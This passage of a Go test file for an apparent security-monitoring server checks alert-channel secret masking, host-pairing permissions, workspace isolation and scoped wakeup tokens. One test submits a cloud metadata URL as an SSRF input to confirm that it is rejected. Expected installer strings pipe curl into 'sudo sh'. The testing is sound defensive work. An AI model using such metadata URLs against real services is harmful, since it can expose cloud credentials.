	token := createKey(t, a, "alert-writer", models.PermAlertsRead, models.PermAlertsWrite)

	const routingKey = "pd-routing-key-1234"
	result, text, isErr := callTool(t, s, token, "upsert_alert_channel", map[string]any{
		"name":         "PagerDuty",
		"type":         "pagerduty",
		"enabled":      true,
		"min_severity": "high",
		"config": map[string]string{
			"routing_key": routingKey,
			"endpoint":    "https://events.pagerduty.com/v2/enqueue",
		},
	})
	if isErr {
		t.Fatalf("upsert_alert_channel pagerduty error: %s", text)
	}
	channel := asMap(t, result["channel"])
	if channel["type"] != "pagerduty" {
		t.Errorf("channel type = %v, want pagerduty", channel["type"])
	}
	if got := asMap(t, channel["config"])["routing_key"]; got != "****1234" {
		t.Errorf("returned routing_key = %v, want masked", got)
	}
	channelID, _ := channel["id"].(string)

	result, text, isErr = callTool(t, s, token, "list_alert_channels", map[string]any{})
	if isErr {
		t.Fatalf("list_alert_channels error: %s", text)
	}
	channels := asSlice(t, result["channels"])
	if len(channels) != 1 {
		t.Fatalf("channel count = %d, want 1", len(channels))
	}
	if got := asMap(t, asMap(t, channels[0])["config"])["routing_key"]; got != "****1234" {
		t.Errorf("listed routing_key = %v, want masked", got)
	}

	stored, err := st.GetAlertChannel(ctx, models.DefaultWorkspaceID, channelID)
	if err != nil {
		t.Fatalf("get alert channel: %v", err)
	}
	if stored.Config["routing_key"] != routingKey {
		t.Errorf("stored routing_key = %q, want raw secret", stored.Config["routing_key"])
	}

	result, text, isErr = callTool(t, s, token, "upsert_alert_channel", map[string]any{
		"id":           channelID,
		"name":         "PagerDuty v2",
		"type":         "pagerduty",
		"enabled":      true,
		"min_severity": "critical",
		"config": map[string]string{
			"routing_key": "****1234",
			"endpoint":    "https://events.pagerduty.com/v2/enqueue",
		},
	})
	if isErr {
		t.Fatalf("update alert channel error: %s", text)
	}
	if got := asMap(t, asMap(t, result["channel"])["config"])["routing_key"]; got != "****1234" {
		t.Errorf("updated routing_key = %v, want masked", got)
	}
	stored, err = st.GetAlertChannel(ctx, models.DefaultWorkspaceID, channelID)
	if err != nil {
		t.Fatalf("get alert channel after update: %v", err)
	}
	if stored.Config["routing_key"] != routingKey {
		t.Errorf("routing_key after masked update = %q, want %q", stored.Config["routing_key"], routingKey)
	}
}

func TestUpsertAlertChannelRejectsMetadataURL(t *testing.T) {
	t.Parallel()
	s, _, a := newTestServer(t)
	token := createKey(t, a, "alert-writer", models.PermAlertsRead, models.PermAlertsWrite)

	_, text, isErr := callTool(t, s, token, "upsert_alert_channel", map[string]any{
		"name":         "SSRF",
		"type":         "webhook",
		"enabled":      true,
		"min_severity": "high",
		"config":       map[string]string{"url": "http://169.254.169.254/latest/meta-data/"},
	})
	if !isErr {
		t.Fatal("upsert_alert_channel accepted a cloud metadata URL")
	}
	if !strings.Contains(text, "invalid channel config") {
		t.Errorf("error text = %q, want invalid channel config", text)
	}
}

func seedPairing(t *testing.T, st store.Store, id, code string, expiresAt time.Time) {
	t.Helper()
	if err := st.CreateHostPairing(context.Background(), models.HostPairing{
		ID:          id,
		PairingCode: code,
		SecretHash:  "hash-" + id,
		Hostname:    "new-host",
		Status:      models.PairingStatusPending,
		ExpiresAt:   expiresAt,
	}); err != nil {
		t.Fatalf("seed pairing %s: %v", id, err)
	}
}

func TestPairingTools(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	now := time.Now().UTC()
	seedPairing(t, st, "pair_live", "PAIR-LIVE", now.Add(time.Hour))
	seedPairing(t, st, "pair_reject", "PAIR-REJECT", now.Add(time.Hour))
	seedPairing(t, st, "pair_expired", "PAIR-EXPIRED", now.Add(-time.Minute))

	reader := createKey(t, a, "pairing-reader", models.PermHostsRead)
	if _, text, isErr := callTool(t, s, reader, "list_pending_pairings", map[string]any{}); !isErr || text != "forbidden: missing permission hosts:enroll" {
		t.Errorf("list_pending_pairings with hosts:read error = %q isError = %v", text, isErr)
	}

	enroller := createKey(t, a, "pairing-enroller", models.PermHostsEnroll)
	result, text, isErr := callTool(t, s, enroller, "list_pending_pairings", map[string]any{})
	if isErr {
		t.Fatalf("list_pending_pairings error: %s", text)
	}
	pairings := asSlice(t, result["pairings"])
	if len(pairings) != 2 {
		t.Fatalf("pending pairings = %d, want 2 (expired filtered)", len(pairings))
	}
	for _, raw := range pairings {
		if asMap(t, raw)["pairing_code"] == "PAIR-EXPIRED" {
			t.Error("expired pairing leaked into pending list")
		}
	}

	for _, tool := range []string{"approve_pairing", "reject_pairing"} {
		_, text, isErr = callTool(t, s, reader, tool, map[string]any{"code": "PAIR-LIVE"})
		if !isErr || text != "forbidden: missing permission hosts:enroll" {
			t.Errorf("%s with hosts:read error = %q isError = %v", tool, text, isErr)
		}
	}

	result, text, isErr = callTool(t, s, enroller, "approve_pairing", map[string]any{"code": "PAIR-LIVE"})
	if isErr {
		t.Fatalf("approve_pairing error: %s", text)
	}
	approved := asMap(t, result["pairing"])
	if approved["status"] != string(models.PairingStatusApproved) || approved["workspace_id"] != models.DefaultWorkspaceID {
		t.Errorf("approved pairing = %+v", approved)
	}

	result, text, isErr = callTool(t, s, enroller, "reject_pairing", map[string]any{"code": "PAIR-REJECT"})
	if isErr {
		t.Fatalf("reject_pairing error: %s", text)
	}
	if rejected := asMap(t, result["pairing"]); rejected["status"] != string(models.PairingStatusRejected) {
		t.Errorf("rejected pairing = %+v", rejected)
	}

	result, text, isErr = callTool(t, s, enroller, "list_pending_pairings", map[string]any{"status": "pending"})
	if isErr {
		t.Fatalf("list_pending_pairings after transitions error: %s", text)
	}
	if pairings := asSlice(t, result["pairings"]); len(pairings) != 0 {
		t.Errorf("pending pairings after transitions = %+v", pairings)
	}

	result, text, isErr = callTool(t, s, enroller, "list_pending_pairings", map[string]any{"status": "all"})
	if isErr {
		t.Fatalf("list pairings all error: %s", text)
	}
	if pairings := asSlice(t, result["pairings"]); len(pairings) != 1 {
		t.Errorf("all pairings = %d, want 1 (finished pairings are workspace-scoped)", len(pairings))
	}
}

func TestPairingToolsWorkspaceIsolation(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	ctx := context.Background()
	now := time.Now().UTC()
	if err := st.EnsureWorkspace(ctx, models.Workspace{ID: "ws_a", Name: "A", CreatedAt: now}); err != nil {
		t.Fatalf("ensure ws_a: %v", err)
	}
	if err := st.EnsureWorkspace(ctx, models.Workspace{ID: "ws_b", Name: "B", CreatedAt: now}); err != nil {
		t.Fatalf("ensure ws_b: %v", err)
	}
	_, rawA, err := a.CreateAPIKey(ctx, "ws_a", "enroller-a", []string{models.PermHostsEnroll}, nil)
	if err != nil {
		t.Fatalf("create key ws_a: %v", err)
	}
	_, rawB, err := a.CreateAPIKey(ctx, "ws_b", "enroller-b", []string{models.PermHostsEnroll}, nil)
	if err != nil {
		t.Fatalf("create key ws_b: %v", err)
	}
	seed := []models.HostPairing{
		{ID: "pair_a", PairingCode: "PAIR-A", SecretHash: "hash-a", Hostname: "a-host", WorkspaceID: "ws_a", ExpiresAt: now.Add(time.Hour)},
		{ID: "pair_unbound", PairingCode: "PAIR-UNBOUND", SecretHash: "hash-u", Hostname: "u-host", ExpiresAt: now.Add(time.Hour)},
	}
	for _, p := range seed {
		if err := st.CreateHostPairing(ctx, p); err != nil {
			t.Fatalf("seed pairing %s: %v", p.ID, err)
		}
	}

	result, text, isErr := callTool(t, s, rawB, "list_pending_pairings", map[string]any{})
	if isErr {
		t.Fatalf("list_pending_pairings ws_b error: %s", text)
	}
	if pairings := asSlice(t, result["pairings"]); len(pairings) != 0 {
		t.Fatalf("ws_b pending pairings = %+v, want none", pairings)
	}
	result, text, isErr = callTool(t, s, rawB, "list_pending_pairings", map[string]any{"status": "all"})
	if isErr {
		t.Fatalf("list_pending_pairings ws_b all error: %s", text)
	}
	if pairings := asSlice(t, result["pairings"]); len(pairings) != 0 {
		t.Fatalf("ws_b all pairings = %+v, want none", pairings)
	}
	result, text, isErr = callTool(t, s, rawA, "list_pending_pairings", map[string]any{})
	if isErr {
		t.Fatalf("list_pending_pairings ws_a error: %s", text)
	}
	pairings := asSlice(t, result["pairings"])
	if len(pairings) != 1 || asMap(t, pairings[0])["pairing_code"] != "PAIR-A" {
		t.Fatalf("ws_a pending pairings = %+v, want only PAIR-A", pairings)
	}

	for _, code := range []string{"PAIR-A", "PAIR-UNBOUND"} {
		for _, tool := range []string{"approve_pairing", "reject_pairing"} {
			_, text, isErr = callTool(t, s, rawB, tool, map[string]any{"code": code})
			if !isErr || !strings.Contains(text, "not found") {
				t.Errorf("ws_b %s %s error = %q isError = %v, want not found", tool, code, text, isErr)
			}
		}
	}
	unbound, err := st.GetHostPairing(ctx, "pair_unbound")
	if err != nil || unbound.Status != models.PairingStatusPending || unbound.WorkspaceID != "" {
		t.Fatalf("unbound pairing changed = %+v, %v", unbound, err)
	}

	result, text, isErr = callTool(t, s, rawB, "get_agent_install_command", map[string]any{})
	if isErr {
		t.Fatalf("get_agent_install_command ws_b error: %s", text)
	}
	wantCommand := `curl -fsSL --proto '=https' --proto-redir '=https' 'https://vulnfrog.test/install.sh' | sudo sh -s -- --pair --workspace 'ws_b'`
	if result["install_command"] != wantCommand {
		t.Errorf("install_command = %q, want %q", result["install_command"], wantCommand)
	}
	result, text, isErr = callTool(t, s, rawB, "create_enrollment_token", map[string]any{"label": "ws-b-token"})
	if isErr {
		t.Fatalf("create_enrollment_token ws_b error: %s", text)
	}
	wantPair := `curl -fsSL --proto '=https' --proto-redir '=https' 'https://vulnfrog.test/install.sh' | sudo sh -s -- --pair --workspace 'ws_b'`
	if result["pair_command"] != wantPair {
		t.Errorf("pair_command = %q, want %q", result["pair_command"], wantPair)
	}
}

func newWakeupTarget(t *testing.T) (*httptest.Server, <-chan map[string]any) {
	t.Helper()
	received := make(chan map[string]any, 4)
	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		var payload map[string]any
		_ = json.NewDecoder(r.Body).Decode(&payload)
		received <- payload
		w.Header().Set("Content-Type", "application/json")
		_, _ = w.Write([]byte(`{"id":"run_123"}`))
	}))
	t.Cleanup(ts.Close)
	return ts, received
}

func TestWakeupTools(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	s.wakeups = wakeups.NewDispatcher(st, a, nil)
	_ = s.wakeups.SetCanonicalBaseURL(s.baseURL)
	ctx := context.Background()
	writer := createKey(t, a, "wakeup-writer", append([]string{models.PermAlertsWrite}, models.ReadOnlyPermissions()...)...)
	reader := createKey(t, a, "wakeup-reader", models.PermAlertsRead)
	ts, received := newWakeupTarget(t)

	const targetToken = "wakeup-token-secret-9876"
	result, text, isErr := callTool(t, s, writer, "upsert_wakeup", map[string]any{
		"name":              "SOC webhook",
		"target_type":       "agent_webhook",
		"min_severity":      "high",
		"events":            []string{"runtime_detection", "finding_opened"},
		"include_mcp_token": true,
		"config":            map[string]string{"url": ts.URL, "token": targetToken},
	})
	if isErr {
		t.Fatalf("upsert_wakeup error: %s", text)
	}
	wakeup := asMap(t, result["wakeup"])
	if wakeup["enabled"] != true || wakeup["min_severity"] != "high" {
		t.Errorf("wakeup defaults = %+v", wakeup)
	}
	if wakeup["cooldown_minutes"] != float64(30) || wakeup["max_per_hour"] != float64(10) {
		t.Errorf("wakeup limits = %+v", wakeup)
	}
	if got := asMap(t, wakeup["config"])["token"]; got != "****9876" {
		t.Errorf("returned wakeup token = %v, want masked", got)
	}
	wakeupID, _ := wakeup["id"].(string)
	if wakeupID == "" {
		t.Fatal("upsert_wakeup returned empty id")
	}

	stored, err := st.GetAgentWakeup(ctx, models.DefaultWorkspaceID, wakeupID)
	if err != nil {
		t.Fatalf("get wakeup: %v", err)
	}
	if stored.Config["token"] != targetToken || !stored.IncludeMCPToken {
		t.Errorf("stored wakeup = %+v", stored)
	}

	result, text, isErr = callTool(t, s, writer, "upsert_wakeup", map[string]any{
		"id":          wakeupID,
		"name":        "SOC webhook v2",
		"target_type": "agent_webhook",
		"config":      map[string]string{"url": ts.URL, "token": "****9876"},
	})
	if isErr {
		t.Fatalf("update wakeup error: %s", text)
	}
	if got := asMap(t, asMap(t, result["wakeup"])["config"])["token"]; got != "****9876" {
		t.Errorf("updated wakeup token = %v, want masked", got)
	}
	stored, err = st.GetAgentWakeup(ctx, models.DefaultWorkspaceID, wakeupID)
	if err != nil {
		t.Fatalf("get wakeup after update: %v", err)
	}
	if stored.Config["token"] != targetToken {
		t.Errorf("wakeup token after masked update = %q, want raw", stored.Config["token"])
	}

	result, text, isErr = callTool(t, s, reader, "list_wakeups", map[string]any{})
	if isErr {
		t.Fatalf("list_wakeups error: %s", text)
	}
	list := asSlice(t, result["wakeups"])
	if len(list) != 1 {
		t.Fatalf("list_wakeups count = %d, want 1", len(list))
	}
	if got := asMap(t, asMap(t, list[0])["config"])["token"]; got != "****9876" {
		t.Errorf("listed wakeup token = %v, want masked", got)
	}

	for _, tool := range []string{"upsert_wakeup", "delete_wakeup", "test_wakeup"} {
		_, text, isErr = callTool(t, s, reader, tool, map[string]any{
			"id":          wakeupID,
			"name":        "x",
			"target_type": "agent_webhook",
			"config":      map[string]string{"url": ts.URL},
		})
		if !isErr || text != "forbidden: missing permission alerts:write" {
			t.Errorf("%s with alerts:read error = %q isError = %v", tool, text, isErr)
		}
	}

	result, text, isErr = callTool(t, s, writer, "test_wakeup", map[string]any{"id": wakeupID})
	if isErr {
		t.Fatalf("test_wakeup error: %s", text)
	}
	if result["ok"] != true {
		t.Errorf("test_wakeup ok = %v", result["ok"])
	}
	if ev := asMap(t, result["event"]); ev["status"] != "sent" {
		t.Errorf("test_wakeup event = %+v", ev)
	}
	payload := <-received
	if _, ok := asMap(t, payload)["mcp"]; !ok {
		t.Errorf("wakeup payload missing mcp block: %+v", payload)
	}

	result, text, isErr = callTool(t, s, writer, "delete_wakeup", map[string]any{"id": wakeupID})
	if isErr {
		t.Fatalf("delete_wakeup error: %s", text)
	}
	if result["ok"] != true || result["id"] != wakeupID {
		t.Errorf("delete_wakeup result = %+v", result)
	}
	if _, err := st.GetAgentWakeup(ctx, models.DefaultWorkspaceID, wakeupID); !errors.Is(err, store.ErrNotFound) {
		t.Errorf("get deleted wakeup error = %v, want not found", err)
	}
}

func newWakeupTargetWithHeaders(t *testing.T) (*httptest.Server, <-chan map[string]any, <-chan http.Header) {
	t.Helper()
	received := make(chan map[string]any, 4)
	headers := make(chan http.Header, 4)
	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		var payload map[string]any
		_ = json.NewDecoder(r.Body).Decode(&payload)
		received <- payload
		headers <- r.Header.Clone()
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write([]byte(`{"ok":true}`))
	}))
	t.Cleanup(ts.Close)
	return ts, received, headers
}

func mcpBearerRequest(t *testing.T, s *Server, token string, body []byte) *httptest.ResponseRecorder {
	t.Helper()
	req := httptest.NewRequest(http.MethodPost, "/mcp", bytes.NewReader(body))
	req.Header.Set("Authorization", "Bearer "+token)
	req.Header.Set("Content-Type", "application/json")
	rec := httptest.NewRecorder()
	s.ServeHTTP(rec, req)
	return rec
}

func seedActiveCaseForWakeup(t *testing.T, st store.Store, host models.Host) (models.Case, models.Finding) {
	t.Helper()
	ctx := context.Background()
	now := time.Now().UTC()
	finding := models.Finding{
		ID:          "fnd_wakeup_case_1",
		WorkspaceID: host.WorkspaceID,
		HostID:      host.ID,
		Fingerprint: "fp-wakeup-case-1",
		RuleID:      "cve-package",
		Category:    models.CategoryCVE,
		Severity:    models.SeverityCritical,
		Status:      models.FindingStatusOpen,
		Title:       "Vulnerable openssl",
		FirstSeenAt: now,
		LastSeenAt:  now,
	}
	if _, err := st.UpsertFindings(ctx, host.WorkspaceID, host.ID, []models.Finding{finding}, now); err != nil {
		t.Fatalf("UpsertFindings: %v", err)
	}
	state, err := st.GetHostCaseState(ctx, host.WorkspaceID, host.ID)
	if err != nil {
		t.Fatalf("GetHostCaseState: %v", err)
	}
	key := sha256.Sum256([]byte("case-wakeup:" + host.ID))
	memberHash := sha256.Sum256([]byte("member-wakeup:" + finding.ID))
	c := models.Case{
		WorkspaceID:        host.WorkspaceID,
		ID:                 "cas_wakeup_1",
		HostID:             host.ID,
		CaseKey:            key[:],
		Episode:            1,
		Kind:               models.CaseKindPackage,
		TargetJSON:         `{"kind":"package","package_name":"openssl"}`,
		State:              models.CaseStateOpen,
		Severity:           models.SeverityCritical,
		MemberHash:         memberHash[:],
		CreatedMs:          now.UnixMilli(),
		UpdatedMs:          now.UnixMilli(),
		LastSeenMs:         now.UnixMilli(),
		DeliveryStateJSON:  "{}",
		ActiveFindingCount: 1,
	}
	if err := st.ApplyHostCaseReconciliation(ctx, store.CaseReconcileHostUpdate{
		WorkspaceID:            host.WorkspaceID,
		HostID:                 host.ID,
		ExpectedCaseGeneration: state.CaseGeneration,
		ExpectedHostRevision:   state.Revision,
		NowMs:                  now.UnixMilli(),
		UpsertCases:            []models.Case{c},
		CaseFindings: map[string][]models.CaseFinding{
			c.ID: {{
				WorkspaceID: host.WorkspaceID,
				CaseID:      c.ID,
				FindingID:   finding.ID,
				Fingerprint: finding.Fingerprint,
				RuleID:      finding.RuleID,
				Category:    finding.Category,
				TargetHash:  key[:],
				FirstSeenMs: now.UnixMilli(),
				LastSeenMs:  now.UnixMilli(),
				Active:      true,
			}},
		},
	}); err != nil {
		t.Fatalf("ApplyHostCaseReconciliation: %v", err)
	}
	stored, err := st.GetCase(ctx, host.WorkspaceID, c.ID)
	if err != nil {
		t.Fatalf("GetCase: %v", err)
	}
	return *stored, finding
}

func TestWakeupMCPTokenIsReadOnly(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	s.wakeups = wakeups.NewDispatcher(st, a, nil)
	_ = s.wakeups.SetCanonicalBaseURL(s.baseURL)
	host, _ := seedHost(t, st)
	c, finding := seedActiveCaseForWakeup(t, st, host)
	writer := createKey(t, a, "wakeup-writer", append([]string{models.PermAlertsWrite}, models.ReadOnlyPermissions()...)...)
	ts, received, headers := newWakeupTargetWithHeaders(t)

	result, text, isErr := callTool(t, s, writer, "upsert_wakeup", map[string]any{
		"name":              "MCP wakeup",
		"target_type":       "agent_webhook",
		"include_mcp_token": true,
		"config":            map[string]string{"url": ts.URL},
	})
	if isErr {
		t.Fatalf("upsert_wakeup error: %s", text)
	}
	wakeupID, _ := asMap(t, result["wakeup"])["id"].(string)

	// Test wakeups never mint or embed bearer tokens.
	result, text, isErr = callTool(t, s, writer, "test_wakeup", map[string]any{"id": wakeupID})
	if isErr || result["ok"] != true {
		t.Fatalf("test_wakeup error=%s result=%v", text, result)
	}
	testPayload := <-received
	testHeaders := <-headers
	if got := testHeaders.Get("X-Vulnfrog-MCP-Token"); got != "" {
		t.Fatalf("test_wakeup unexpectedly sent MCP token header: %q", got)
	}
	if mcpMap, ok := testPayload["mcp"].(map[string]any); ok {
		if tok, _ := mcpMap["token"].(string); tok != "" {
			t.Fatalf("test_wakeup leaked token in JSON body: %q", tok)
		}
	}

	// Real case dispatch mints a case-scoped token delivered only via header.
	before := time.Now().UTC()
	events := s.wakeups.DispatchCase(context.Background(), host.WorkspaceID, host, c, &finding, models.WakeupEventFindingOpened, s.baseURL)
	if len(events) != 1 || events[0].Status != "sent" {
		t.Fatalf("DispatchCase events = %+v", events)
	}
	payload := <-received
	hdr := <-headers
	token := hdr.Get("X-Vulnfrog-MCP-Token")
	if !strings.HasPrefix(token, "vfo_") {
		t.Fatalf("header X-Vulnfrog-MCP-Token = %q, want vfo_ prefix", token)
	}
	mcpMap := asMap(t, payload["mcp"])
	if bodyTok, _ := mcpMap["token"].(string); bodyTok != "" {
		t.Fatalf("wakeup JSON body leaked bearer token: %q", bodyTok)
	}
	expiresRaw, _ := mcpMap["token_expires_at"].(string)
	expiresAt, err := time.Parse(time.RFC3339, expiresRaw)
	if err != nil {
		t.Fatalf("parse token expiry %q: %v", expiresRaw, err)
	}
	if ttl := expiresAt.Sub(before); ttl < 14*time.Minute || ttl > 16*time.Minute {
		t.Errorf("wakeup mcp token ttl = %v, want about 15m", ttl)
	}

	// Case-bound token may read its assigned case resource, but is denied all tools.
	storedWakeup, err := st.GetAgentWakeup(context.Background(), models.DefaultWorkspaceID, wakeupID)
	if err != nil {
		t.Fatalf("GetAgentWakeup: %v", err)
	}
	readToken, _, err := a.MintCaseWakeupMCPToken(context.Background(), models.DefaultWorkspaceID, *storedWakeup, c.ID, c.Version, finding.ID, models.WakeupEventFindingOpened, s.baseURL+"/mcp", time.Minute)
	if err != nil {
		t.Fatalf("MintCaseWakeupMCPToken: %v", err)
	}
	readReq := []byte(`{"jsonrpc":"2.0","id":1,"method":"resources/read","params":{"uri":"vulnfrog://cases/` + c.ID + `"}}`)
	readRec := mcpBearerRequest(t, s, readToken, readReq)
	if readRec.Code != http.StatusOK || strings.Contains(readRec.Body.String(), `"error"`) {
		t.Fatalf("case token resources/read failed: code=%d body=%s", readRec.Code, readRec.Body.String())
	}
	for _, toolName := range []string{"list_hosts", "suppress_finding", "approve_pairing"} {
		body := []byte(`{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"` + toolName + `","arguments":{}}}`)
		rec := mcpBearerRequest(t, s, readToken, body)
		if !strings.Contains(rec.Body.String(), `-32024`) {
			t.Errorf("case token tools/call(%s) = %s, want -32024 forbidden", toolName, rec.Body.String())
		}
	}
	crossWS := httptest.NewRequest(http.MethodPost, "/mcp?workspace=ws_other", bytes.NewReader(readReq))
	crossWS.Header.Set("Authorization", "Bearer "+readToken)
	crossRec := httptest.NewRecorder()
	s.ServeHTTP(crossRec, crossWS)
	if crossRec.Code != http.StatusForbidden {
		t.Errorf("case token workspace override status = %d, want 403", crossRec.Code)
	}
}

func TestWakeupToolsIncludeMCPTokenAuthorization(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	s.wakeups = wakeups.NewDispatcher(st, a, nil)
	_ = s.wakeups.SetCanonicalBaseURL(s.baseURL)
	ctx := context.Background()
	ts, received := newWakeupTarget(t)
	alertsWriter := createKey(t, a, "alerts-writer", models.PermAlertsRead, models.PermAlertsWrite)
	delegator := createKey(t, a, "wakeup-delegator", append([]string{models.PermAlertsWrite}, models.ReadOnlyPermissions()...)...)

	result, text, isErr := callTool(t, s, alertsWriter, "upsert_wakeup", map[string]any{
		"name": "plain wakeup", "target_type": "agent_webhook",
		"config": map[string]string{"url": ts.URL},
	})
	if isErr {
		t.Fatalf("alerts:write create plain wakeup error: %s", text)
	}
	plainID, _ := asMap(t, result["wakeup"])["id"].(string)
	if plainID == "" {
		t.Fatal("upsert_wakeup returned empty id")
	}
	if _, text, isErr = callTool(t, s, alertsWriter, "upsert_wakeup", map[string]any{
		"id": plainID, "name": "plain wakeup v2", "target_type": "agent_webhook",
		"config": map[string]string{"url": ts.URL},
	}); isErr {
		t.Fatalf("alerts:write update plain wakeup error: %s", text)
	}
	if _, text, isErr = callTool(t, s, alertsWriter, "test_wakeup", map[string]any{"id": plainID}); isErr {
		t.Fatalf("alerts:write test plain wakeup error: %s", text)
	}
	<-received
	if _, text, isErr = callTool(t, s, alertsWriter, "delete_wakeup", map[string]any{"id": plainID}); isErr {
		t.Fatalf("alerts:write delete plain wakeup error: %s", text)
	}

	_, text, isErr = callTool(t, s, alertsWriter, "upsert_wakeup", map[string]any{
		"name": "token wakeup", "target_type": "agent_webhook", "include_mcp_token": true,
		"config": map[string]string{"url": ts.URL},
	})
	if !isErr || !strings.Contains(text, "forbidden:") {
		t.Errorf("alerts:write create include_mcp_token wakeup error = %q isError = %v", text, isErr)
	}
	if result, text, isErr = callTool(t, s, alertsWriter, "list_wakeups", map[string]any{}); isErr {
		t.Fatalf("list_wakeups error: %s", text)
	}
	if list := asSlice(t, result["wakeups"]); len(list) != 0 {
		t.Errorf("forbidden create persisted wakeups = %+v", list)
	}

	result, text, isErr = callTool(t, s, delegator, "upsert_wakeup", map[string]any{
		"name": "token wakeup", "target_type": "agent_webhook", "include_mcp_token": true,
		"config": map[string]string{"url": ts.URL},
	})
	if isErr {
		t.Fatalf("delegator create include_mcp_token wakeup error: %s", text)
	}
	wakeupID, _ := asMap(t, result["wakeup"])["id"].(string)
	if wakeupID == "" {
		t.Fatal("upsert_wakeup returned empty id")
	}
	stored, err := st.GetAgentWakeup(ctx, models.DefaultWorkspaceID, wakeupID)
	if err != nil {
		t.Fatalf("get wakeup: %v", err)
	}
	if !stored.IncludeMCPToken || stored.DelegatedByType != models.WakeupDelegatorAPIKey || stored.DelegatedByKeyID == "" {
		t.Errorf("delegated wakeup provenance = %+v", stored)
	}
	result, text, isErr = callTool(t, s, delegator, "test_wakeup", map[string]any{"id": wakeupID})
	if isErr {
		t.Fatalf("delegator test_wakeup error: %s", text)
	}
	testBody := <-received
	if mcpMap, ok := testBody["mcp"].(map[string]any); ok {
		if token, _ := mcpMap["token"].(string); token != "" {
			t.Errorf("delegator test_wakeup unexpectedly leaked token %q in JSON body", token)
		}
	}

	result, text, isErr = callTool(t, s, alertsWriter, "upsert_wakeup", map[string]any{
		"name": "upgrade target", "target_type": "agent_webhook",
		"config": map[string]string{"url": ts.URL},
	})
	if isErr {
		t.Fatalf("create upgrade target error: %s", text)
	}
	upgradeID, _ := asMap(t, result["wakeup"])["id"].(string)
	_, text, isErr = callTool(t, s, alertsWriter, "upsert_wakeup", map[string]any{
		"id": upgradeID, "name": "upgrade target", "target_type": "agent_webhook", "include_mcp_token": true,
		"config": map[string]string{"url": ts.URL},
	})
	if !isErr || !strings.Contains(text, "forbidden:") {
		t.Errorf("alerts:write enable include_mcp_token on update error = %q isError = %v", text, isErr)
	}
	if stored, err = st.GetAgentWakeup(ctx, models.DefaultWorkspaceID, upgradeID); err != nil {
		t.Fatalf("get upgrade target: %v", err)
	}
	if stored.IncludeMCPToken {
		t.Error("forbidden update persisted include_mcp_token")
	}

	_, text, isErr = callTool(t, s, alertsWriter, "upsert_wakeup", map[string]any{
		"id": wakeupID, "name": "hijacked", "target_type": "agent_webhook",
		"config": map[string]string{"url": ts.URL},
	})
	if !isErr || !strings.Contains(text, "forbidden:") {
		t.Errorf("alerts:write update delegated wakeup error = %q isError = %v", text, isErr)
	}
	if stored, err = st.GetAgentWakeup(ctx, models.DefaultWorkspaceID, wakeupID); err != nil {
		t.Fatalf("get delegated wakeup: %v", err)
	}
	if stored.Name != "token wakeup" {
		t.Errorf("forbidden update changed wakeup name to %q", stored.Name)
	}

	_, text, isErr = callTool(t, s, alertsWriter, "test_wakeup", map[string]any{"id": wakeupID})
	if !isErr || !strings.Contains(text, "forbidden:") {
		t.Errorf("alerts:write test delegated wakeup error = %q isError = %v", text, isErr)
	}
	select {
	case payload := <-received:
		t.Fatalf("forbidden wakeup test delivered payload: %+v", payload)
	default:
	}
}

func TestWakeupToolsAlertsWriteOnlyAndProvenance(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	s.wakeups = wakeups.NewDispatcher(st, a, nil)
	_ = s.wakeups.SetCanonicalBaseURL(s.baseURL)
	ctx := context.Background()
	ts, received := newWakeupTarget(t)
	writeOnly := createKey(t, a, "alerts-write-only", models.PermAlertsWrite)
	delegator := createKey(t, a, "wakeup-delegator", append([]string{models.PermAlertsWrite}, models.ReadOnlyPermissions()...)...)

	result, text, isErr := callTool(t, s, writeOnly, "upsert_wakeup", map[string]any{
		"name": "plain wakeup", "target_type": "agent_webhook",
		"config": map[string]string{"url": ts.URL},
	})
	if isErr {
		t.Fatalf("alerts:write-only create plain wakeup error: %s", text)
	}
	plainID, _ := asMap(t, result["wakeup"])["id"].(string)
	if plainID == "" {
		t.Fatal("upsert_wakeup returned empty id")
	}
	if _, text, isErr = callTool(t, s, writeOnly, "upsert_wakeup", map[string]any{
		"id": plainID, "name": "plain wakeup v2", "target_type": "agent_webhook",
		"config": map[string]string{"url": ts.URL},
	}); isErr {
		t.Fatalf("alerts:write-only update plain wakeup error: %s", text)
	}
	if _, text, isErr = callTool(t, s, writeOnly, "test_wakeup", map[string]any{"id": plainID}); isErr {
		t.Fatalf("alerts:write-only test plain wakeup error: %s", text)
	}
	<-received
	if _, text, isErr = callTool(t, s, writeOnly, "delete_wakeup", map[string]any{"id": plainID}); isErr {
		t.Fatalf("alerts:write-only delete plain wakeup error: %s", text)
	}

	_, text, isErr = callTool(t, s, writeOnly, "upsert_wakeup", map[string]any{
		"name": "token wakeup", "target_type": "agent_webhook", "include_mcp_token": true,
		"config": map[string]string{"url": ts.URL},
	})
	if !isErr || !strings.Contains(text, "forbidden:") {
		t.Errorf("alerts:write-only create include_mcp_token wakeup error = %q isError = %v", text, isErr)
	}

	result, text, isErr = callTool(t, s, writeOnly, "upsert_wakeup", map[string]any{
		"name": "upgrade target", "target_type": "agent_webhook",
		"config": map[string]string{"url": ts.URL},
	})
	if isErr {
		t.Fatalf("create upgrade target error: %s", text)
	}
	upgradeID, _ := asMap(t, result["wakeup"])["id"].(string)
	_, text, isErr = callTool(t, s, writeOnly, "upsert_wakeup", map[string]any{
		"id": upgradeID, "name": "upgrade target", "target_type": "agent_webhook", "include_mcp_token": true,
		"config": map[string]string{"url": ts.URL},
	})
	if !isErr || !strings.Contains(text, "forbidden:") {
		t.Errorf("alerts:write-only enable include_mcp_token on update error = %q isError = %v", text, isErr)
	}
	stored, err := st.GetAgentWakeup(ctx, models.DefaultWorkspaceID, upgradeID)
	if err != nil {
		t.Fatalf("get upgrade target: %v", err)
	}
	if stored.IncludeMCPToken {
		t.Error("forbidden update persisted include_mcp_token")
	}

	result, text, isErr = callTool(t, s, delegator, "upsert_wakeup", map[string]any{
		"name": "token wakeup", "target_type": "agent_webhook", "include_mcp_token": true,
		"config": map[string]string{"url": ts.URL},
	})
	if isErr {
